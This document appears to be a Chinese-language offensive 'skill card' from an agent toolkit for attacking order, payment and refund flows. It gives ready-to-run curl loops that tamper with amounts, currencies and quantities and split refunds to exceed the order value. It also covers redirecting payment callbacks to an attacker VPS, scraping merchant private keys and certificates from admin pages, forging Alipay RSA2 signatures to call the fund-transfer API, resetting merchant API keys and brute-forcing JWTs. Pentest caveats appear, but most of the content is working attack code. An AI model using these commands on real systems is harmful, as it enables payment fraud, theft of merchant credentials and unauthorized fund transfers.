---
name: payment-integrity
aliases: ["改金额能不能过", "一分钱把单下下来", "退款金额改大点", "下单价格改成零"]
description: >-
  下单/支付/退款/充值流程的金额与账本完整性工序卡。触发：请求里出现 amount / price / total / fee /
  currency / quantity / fx_rate，且有 prepay / pay / refund / notify 端点；或后台配置页出现
  app_id + 私钥 + 三张证书；或同一订单在「页面价格」与「订单回显金额」两次不一致；或退款接口没有
  refund_no / 幂等键。产出：一句结论 + 被服务端接受的篡改报文 + 资金差额（含分/元单位与币种）。
group: biz
chain_stage: ② 互联网资产权限·资金面
absorbed:
  - business-logic-payment §1 负金额/零金额 / §2 浮点精度 / §3 并发双花
  - alipay-merchant-api-credential-ops §一 签名复现 / §二 三步验证阶梯 / §二·五 参数集
version: 1.0.0
---

# 支付与账本完整性（金额、币种、退款、签名、取钥）

## 一、触发信号

- 请求体或 query 出现 `amount / price / total / total_amount / pay_amount / fee / real_amount / discount / currency / fx_rate / quantity`。
- 端点形态：`/prepay`、`/create_order`、`/pay`、`/pay/confirm`、`/refund`、`/refund/apply`、`/notify`、`/callback`、`/recharge`、`/wallet/withdraw`。
- 退款端点**没有** `refund_no / idempotency_key / request_id` 之一，或能传 `order_id` 而退款金额由客户端给。
- 后台「支付通道 / 商户设置 / 接口配置」页出现 `app_id`、`private_key`、`app_cert_public_key`、`ali_public_key`、`alipay_root_cert`、`mch_id`、`api_key`；或币种与金额**分两字段发**（改一处能过、改两处也能过，最好打）。

## 二、判据（先定什么算拿到）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `payment-confirmed` | 服务端在**订单表/账本**里落下了被篡改的金额或币种，且差额可量化：① 改回原值差额消失（对照成立）② 差额在两个独立读点可见（订单详情 + 余额/流水）③ 差额已换算成同一单位（分/元、本位币） | 原始报文 + 篡改报文 + 两个读点的 JSON 片段 + 差额算式 |
| `payment-confirmed`（凭据线） | 持有商户 `app_id`+私钥且做到：① `alipay.trade.query` 随机单号回 `ACQ.TRADE_NOT_EXIST`（验签活）② `alipay.fund.trans.common.query` 用**平台真实单号**回 `status:SUCCESS`（官方流水可读）③ 报「能转账」必须补控制变量双测；单点 `PAYEE_NOT_EXIST` 不作数 | 三步各自响应原文 + 出错码 + 证书 SN 计算值 |
| `payment-unverified` | 篡改请求回 200，但金额只在**回显字段**变了、订单表未改；或只跑了 0.01 测试单没核对到账；或凭据只能读账没做双测 | 只进台账，不进报告 |
| `payment-hint` | 文案/错误码/精度随参数变化（`金额格式错误`→`余额不足`、`0.001` 被截成 `0`、`currency` 非法值走不同分支），但无资金差 | 记变化前后文案与参数值 |
| `false-positive` | ① 只有前端 DOM/JS 变量变了，服务端订单金额与改前一致 ② 沙箱/演示商户（`app_id` 以 `2021` 开头且后台标「测试」） ③ 差额是**分与元**误解（100 分 vs 1 元），或虚拟配额（补贴/赠送）被当成真实资金 | 写明排除依据，改写结论 |

硬门槛：**差额必须同一单位、两个读点、可回滚对照**。只报「把 amount 改成 0.01 返回 200」= 未验证；只报「账面总额 29 亿」而没分「账面 / 实收」= `false-positive`。

## 三、命令

### 3.1 先把一条完整链路抓下来（别在残缺报文上做矩阵）
```bash
mkdir -p <RUN>/03-payment
H=(-H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json')
curl -sS "${H[@]}" -X POST 'https://<TARGET>/api/order/create' -d '{"product_id":<PID>,"quantity":1,"currency":"CNY"}' -o /tmp/p1.json -w 'create:%{http_code}\n'
curl -sS "${H[@]}" -X POST 'https://<TARGET>/api/pay/prepay' -d '{"order_id":"<OID>"}' -o /tmp/p2.json -w 'prepay:%{http_code}\n'
curl -sS "${H[@]}" 'https://<TARGET>/api/order/<OID>' -o /tmp/p3.json -w 'detail:%{http_code}\n'
curl -sS "${H[@]}" 'https://<TARGET>/api/wallet/flow?page=1&limit=20' -o /tmp/p4.json -w 'flow:%{http_code}\n'
for f in /tmp/p1.json /tmp/p2.json /tmp/p3.json; do echo "== $f"; jq -r 'paths(scalars)|join(".")' "$f" | grep -Ei 'amount|price|fee|total|money|currency' ; done
```
金额通道常藏在嵌套对象（`data.order.total_fee`）：只改顶层无效不代表没洞，先把这个 key 清单列全。

### 3.2 金额与币种篡改矩阵（一条命令全打一遍）
```bash
BASE='https://<TARGET>/api/order/create'
for a in -1 -0.01 0 0.001 1e-3 1E3 '"1"' '1,1' null '[]' 2147483647 2147483648 9223372036854775807; do
  code=$(curl -s -o /tmp/r.json -w '%{http_code}' -X POST "$BASE" -H "Authorization: Bearer <TOKEN>" \
    -H 'Content-Type: application/json' -d "{\"product_id\":<PID>,\"quantity\":1,\"amount\":$a,\"currency\":\"CNY\"}")
  printf 'amount=%-22s %s %s\n' "$a" "$code" "$(jq -rc '{pay:(.data.pay_amount//.data.amount//.data.total),oid:(.data.order_id//.data.order_no),msg:(.msg//.message)}' /tmp/r.json 2>/dev/null)"
done
for c in CNY USD JPY KHR VND BTC '' 'CNY,USD' 'usd'; do          # 币种/汇率独立通道：两个字段都改、只改一个各试一轮
  printf 'cur=%-8s -> ' "$c"; curl -s -X POST "$BASE" -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
    -d "{\"product_id\":<PID>,\"quantity\":1,\"amount\":100,\"currency\":\"$c\",\"fx_rate\":1}" | jq -rc '{cur:(.data.currency//"-"),pay:(.data.pay_amount//.data.amount//"-")}'
done
```
看三点：`pay` 是否随 `amount` 变、`amount` 与实际扣款是否同源、`currency` 变了 `pay` 是否按汇率变（不变 = 币种字段被丢弃）。

### 3.3 数量混用与退款超额
```bash
for q in 0 -1 0.5 99999 1e9; do printf 'qty=%s -> ' "$q"; curl -s -X POST 'https://<TARGET>/api/cart/checkout' \
  -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
  -d "{\"product_id\":<PID>,\"quantity\":$q,\"price\":1}" | jq -rc '{total:(.data.total//.data.pay_amount)}'; done
for i in 1 2 3; do   # 原单 100 元，分三次各退 60 → 合计 180 > 100
  curl -s -X POST 'https://<TARGET>/api/refund/apply' -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
    -d "{\"order_id\":\"<OID>\",\"amount\":60,\"reason\":\"t$i\"}" | jq -rc '{code:(.code//.status),rid:(.data.refund_id//"-")}'
done
curl -s 'https://<TARGET>/api/refund/list?page=1&limit=50' -H "Authorization: Bearer <TOKEN>" \
  | jq -r ".data.list[]? | select(.order_id==\"<OID>\") | .amount" | paste -sd+ | bc
```
**先跑串行**：串行就超额的不需要并发。退款并发打双花交 `race-condition`；同一 `refund_no` 重放是最直接的幂等缺口。

把 `notify_url` 改指向自己的接收端，看网关异步通知里到底带不带 `sign` 与 `total_amount`（决定能不能伪造回调）：
```bash
nohup socat -v TCP-LISTEN:8088,fork,reuseaddr SYSTEM:'tee -a <RUN>/03-payment/notify.raw' &   # 在 <VPS> 上跑
curl -s -X POST 'https://<TARGET>/api/pay/prepay' -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
  -d '{"order_id":"<OID>","notify_url":"http://<VPS>:8088/notify"}' | jq -c '.data|{pay_url,notify_url}'
cat <RUN>/03-payment/notify.raw   # 有 sign 就去 §3.4 复现；无 sign 且接受任意 total_amount ⇒ 直接转 payment-callback-forgery
```

### 3.4 签名复现（不做这步，后面全是无效请求）
参数按键排序 → `k=v&k=v`（值不 URL 编码、空值剔除、`sign` 不参与）→ RSA2(SHA256/PKCS1v15) → base64。证书模式额外带两个参数且**参与签名**：`app_cert_sn = md5(issuer.rfc4514_string() + 十进制 serial)`，`alipay_root_cert_sn = 根证书包内所有 SHA256WithRSA 证书 SN 用 _ 拼接`。
```python
import json, base64, hashlib
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
def cert_sn(p):
    c = x509.load_pem_x509_certificate(open(p, 'rb').read())
    return hashlib.md5((c.issuer.rfc4514_string() + str(c.serial_number)).encode()).hexdigest()
def root_cert_sn(p):
    out = []
    for blk in open(p).read().split('-----END CERTIFICATE-----'):
        if 'BEGIN CERTIFICATE' not in blk: continue
        try:
            c = x509.load_pem_x509_certificate((blk + '-----END CERTIFICATE-----\n').encode())
            if isinstance(c.public_key(), rsa.RSAPublicKey):     # 包内混 SM2(1.2.156.10197.1.501) → 跳过，别整包崩
                out.append(hashlib.md5((c.issuer.rfc4514_string() + str(c.serial_number)).encode()).hexdigest())
        except Exception: continue
    return '_'.join(out)
def rsa2(params, key_path):
    k = serialization.load_pem_private_key(open(key_path, 'rb').read(), password=None)
    s = '&'.join(f'{a}={b}' for a, b in sorted(params.items()) if b not in ('', None) and a != 'sign')
    return base64.b64encode(k.sign(s.encode(), padding.PKCS1v15(), hashes.SHA256())).decode()
biz = {"out_biz_no": "<BIZ_NO>", "payee_type": "ALIPAY_LOGONID", "trans_amount": "0.01",
       "transfer_scene_name": "", "transfer_scene_report_infos": [{"info_type": "收款方账户类型", "info_content": "支付宝账户"}]}
p = {"app_id": "<APPID>", "method": "alipay.fund.trans.uni.transfer", "charset": "utf-8", "sign_type": "RSA2",
     "timestamp": "<YYYY-MM-DD HH:MM:SS>", "version": "1.0", "app_cert_sn": cert_sn('<APPCRT>'),
     "alipay_root_cert_sn": root_cert_sn('<ROOTBUNDLE>'),
     "biz_content": json.dumps(biz, ensure_ascii=True, separators=(',', ':'))}   # 带中文必须 ensure_ascii=True
p['sign'] = rsa2(p, '<APPKEY>'); print(p['sign'])
```
两个必踩坑：`biz_content` 里有**嵌套结构+中文**时用 `ensure_ascii=False` 必回 `isv.invalid-signature`（而顶层单个中文字段用 UTF-8 反而能过，极易误判成参数名错去逐个二分）；根证书包混国密会让 `cryptography` 抛 `UnsupportedAlgorithm`，逐块 `try/except` 跳过。

### 3.5 支付栈取钥 + 三步验证（零资金、零副作用、顺序不可反）
```bash
# 取钥来源：后台配置页 / 前端 bundle / 公开证书路径（证书常躺 /uploads/YYYYMMDD/<md5>.crt，无需登录）
curl -s 'https://<TARGET>/admin/pay/config' -H 'Cookie: <ADMIN_COOKIE>' | jq -r '.. | strings | select(test("\\.(crt|pem|p12)$"))' \
  | while read -r u; do curl -sS "https://<TARGET>$u" -o "/tmp/key_$(basename "$u")" -w "%{http_code} $u\n"; done
grep -rl 'BEGIN.*PRIVATE KEY' /tmp/key_* 2>/dev/null
```

| 步 | 调用 | 判据 |
|---|---|---|
| ① 验签活 | `alipay.trade.query {out_trade_no: 随机 20 位}` | `ACQ.TRADE_NOT_EXIST` = 签名对、app 活 |
| ② 付款权 | `alipay.fund.trans.uni.transfer` 向**不存在**账号发 0.01 + 假实名 | `10000` = 该轨道真能出钱；`PAYEE_NOT_EXIST` = **不能证明可转账**（缺场景参数/未签约/收款人错，三种同码）；`isv.insufficient-isv-permissions` = 无 |
| ③ 读账 | `alipay.fund.trans.common.query {out_biz_no: 平台真实单号}` | `status:SUCCESS` = 官方流水可读，可作取证 |

控制变量双测（② 的唯一正确判法）：**同 app × 已知有效收款人**（从平台转账表抠 `ali_identity`+`ali_name`，全角半角括号逐字节对上）× **同收款人 × 多个 app**。同一收款人不同 app 结果不同 ⇒ 变量在 app（未签约），不在收款人。

| 返回码 | 含义 |
|---|---|
| `isv.invalid-signature` | 签名串错（含了 sign / 漏 app_cert_sn / 值被 URL 编码 / 中文未 ascii） |
| `isv.missing-app-cert-sn` / `isv.invalid-alipay-root-cert-sn` | 没带 `app_cert_sn`（**不是没权限**）/ 根证书 SN 没按链拼或没跳 SM2 |
| `isv.missing-signature-config` | 该 app 未配置此签名算法（拿 RSA1 探一发可反证 app_id 存在） |
| `ACQ.TRADE_NOT_EXIST` / `ORDER_NOT_EXIST` | ✅ 验签通过、app 存活 / 该接口可用只是单号不存在 |

### 3.6 落库与单位自证
```bash
printf '| 时间 | 端点 | 篡改字段 | 原值 | 篡改值 | 服务端落账 | 差额(分) | 读点A | 读点B |\n|---|---|---|---|---|---|---|---|---|\n' >> <RUN>/03-payment.md
printf '| %s | /api/order/create | amount | 100.00 | 0.01 | 0.01 | -9999 | order/%s | wallet.flow#%s |\n' "$(date -Is)" '<OID>' '<FLOW_ID>' >> <RUN>/03-payment.md
```

### 补充：crypto-payment-gateway-pentest 的可执行细节

**托管收单网关（Next.js/CF 前端 + OpenResty API + 商户 `X-API-Key` + 公开 `/api/v1/pay/public/*`）的攻击顺序：先认证面，不喷字典**

```bash
# ① 有没有效：/me + 任意 key 校验（这一步不过，后面全是自嗨）
curl -s "https://<TARGET>/api/v1/me" -H "X-API-Key: <KEY>"
# ② step-up 换 ticket，再 reset-key —— 新 api_key 只在响应里出现一次，立刻存
curl -s -X POST "https://<TARGET>/api/v1/step-up/verify" -H "X-API-Key: <KEY>" \
  -H 'Content-Type: application/json' -d '{"method":"password","password":"<PW>"}'
curl -s -X POST "https://<TARGET>/api/v1/merchant/reset-key" -H "X-API-Key: <KEY>" -H 'Content-Type: application/json' -d '{}'
```

- **`__Host-` 前缀 cookie 会被 python `http.cookiejar` 直接丢掉**：自己解析 `Set-Cookie` 塞进 dict 再手写 `Cookie:` 头，否则永远「请提供有效登录会话」。
- `Origin` 白名单常只放主域（apex）：Origin 不对回「登录会话来源不受信任」，会话本身没错——别当成登录失败去撞密码。
- 注册/重置路径名很具体：`/public/send-register-code`、`/public/send-reset-password-code`、`/public/reset-password`；`forgot-password`/`send-reset-code` 是 404，不是功能不存在。
- JSON 字段常 PascalCase：`Email`/`Password`/`VerificationCode`/`TurnstileToken`；写 `turnstile_token` 会回 51「The TurnstileToken field is required」——按 51 报的下一个缺失字段逐个补，比猜快。
- Turnstile 拿 sitekey：CDP 里 `turnstile.render` 的参数，或 iframe URL 里 `challenges.cloudflare.com/.../0x4AAAAA...`；headless 常拿不到 token，没 solver 就停，别烧小时。
- Passkey：未认证 `POST /public/passkeys/login/begin {email}` 回 `available` + `allowCredentials` 只是**员工账号信号**，finish 要真 WebAuthn；伪造 credential 回 51「Credential required」。

**签名可伪造范围（决定这一击值多少钱）**

```
HMAC-SHA256( sha256(api_key), ksort(params) + "&key=" + sha256(api_key) )
```

- 只能伪造**本商户**的金额/回调地址；换商户没有对方 key 就不成立——报告里必须写清「作用域 = 该商户」，别写成平台级。
- webhook/回调的 egress IP ≠ 站点源站（常见 SSH-only worker）：别把「回调从 A 发出」当成源站定位证据。
- 回调 SSRF 打 127.0.0.1 回 `90001` ≠ 没发起请求：先看 DNS 错误串与公开侧 oracle，再判死活。

**余额/流水动词（404 不等于接口不存在）**：`/balance/detail` 常只吃 GET（POST 404），`/balance/ledger/list` 常只吃 POST `{page,pageSize}`（GET 404）；提现要带 `network`（有时外加 amount），0 余额建单回 `30002`。**mark-paid、负金额订单 ≠ 余额入账、≠ 订阅权益绕过**——两条线分开取证。

**JWT（拿到会话后再谈）**：rockyou 跑完没出就直接停；用 loot（`api_key`、`whsec`、`pub`、`mch`、`sha256(api_key)`、邀请码）造一个小定向字典打一发即可；`alg=none`/空密钥多数回「令牌解析失败」，伪造 admin claim 属噪声。

> 原脚本与字典仍在 hermes-skills/security/crypto-payment-gateway-pentest/references/ 下，未移动。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 金额被接受、差额可复现 | 放大到最大可下单量，算单次收益 × 可重复次数 | 本卡 §3.2，出报告 |
| 回调可伪造（无验签/可改 `total_amount`） | 直接造已支付订单 | `payment-callback-forgery` |
| 退款无幂等 / 并发可超额 | 转并发打双花 | `race-condition` |
| 拿到商户 app_id+私钥（证书模式） | 三步验证 → 读官方账本做资金证据 | 本卡 §3.5 |
| 私钥可转账且有真实归集账户 | 停手，只记录可转额度与凭据，不做真实出款 | `exfil` 的凭据段 / 报告 |
| 金额通道伴 IDOR（order_id 可换） | 读他人订单与流水 | `idor-bola` |

## 五、常见假阴性（最容易判成「没洞」）

1. **金额藏在嵌套对象里**：只改顶层 `amount` 没反应，`data.order.total_fee` 才是真通道。抓包时把金额语义的 key 列全再逐个改（§3.1 那行 jq）。
2. **分与元差 100 倍被当「篡改无效」**：改成 `1` 时服务端按 1 分算（0.01 元），你以为失败其实成功了。所有差额**先问单位**。
3. **沙箱网关**：`app_id` 以 `2021` 开头、后台标「测试」、网关域名带 `sandbox` —— 这类「转账成功」不作数，也不能当资金证据。
4. **只在同一账号的两个读点比对**：余额与流水来自同一缓存，看着一致其实都没落库。必须换读点（后台订单列表 / 对账单 / 另一客户端），或重新登录后复读。
5. **币种字段被忽略**（不校验也不换算）：`currency=USD` 回 200 看着「通过」，实际按 CNY 扣款——这算 `hint`，但配上 `fx_rate` 独立通道就可能是真洞，两个字段要分开测。
6. **退款串行就超额，你却直接上了并发**：并发打不出差额时会误判成「无漏洞」。串行基线必须先跑。

## 六、清理与留痕

- **不留下真实资金差**：测试单只用 0.01；一旦发现超额退款立刻停止继续退，登记已退金额并在报告里写明需业务方冲正（给出 `order_id` + 每笔 `refund_id` + 合计）。别自己调内部接口「退回去」——那会在账本里多出一条来源不明的流水，把证据链搞脏。
- 自己创建的测试商户应用、上传的测试证书、注册的测试账号：结束前列清单（`app_id` / 账号 / 时间）交业务方处置，不自行删除后台数据。
- 落盘三件套：`03-payment/<端点>.request.txt`（原始报文，保留请求行 + `Host` + 鉴权头 + body，能粘进 Yakit/Burp Repeater）、`.response.json`（原件不裁剪）、`03-payment.md`（差额算式表）。

## 七、与相邻卡的分工

本卡只管「钱数与币种在服务端被接受成什么样」，以及「手里这套商户凭据能读能付到什么程度」。并发双花交 `race-condition`；回调伪造交 `payment-callback-forgery`；订单状态跳步交 `order-state-machine`；积分/券的非资金权益交 `business-logic-misc`；把订单表整表拉出来交 `api-bulk-dump`。
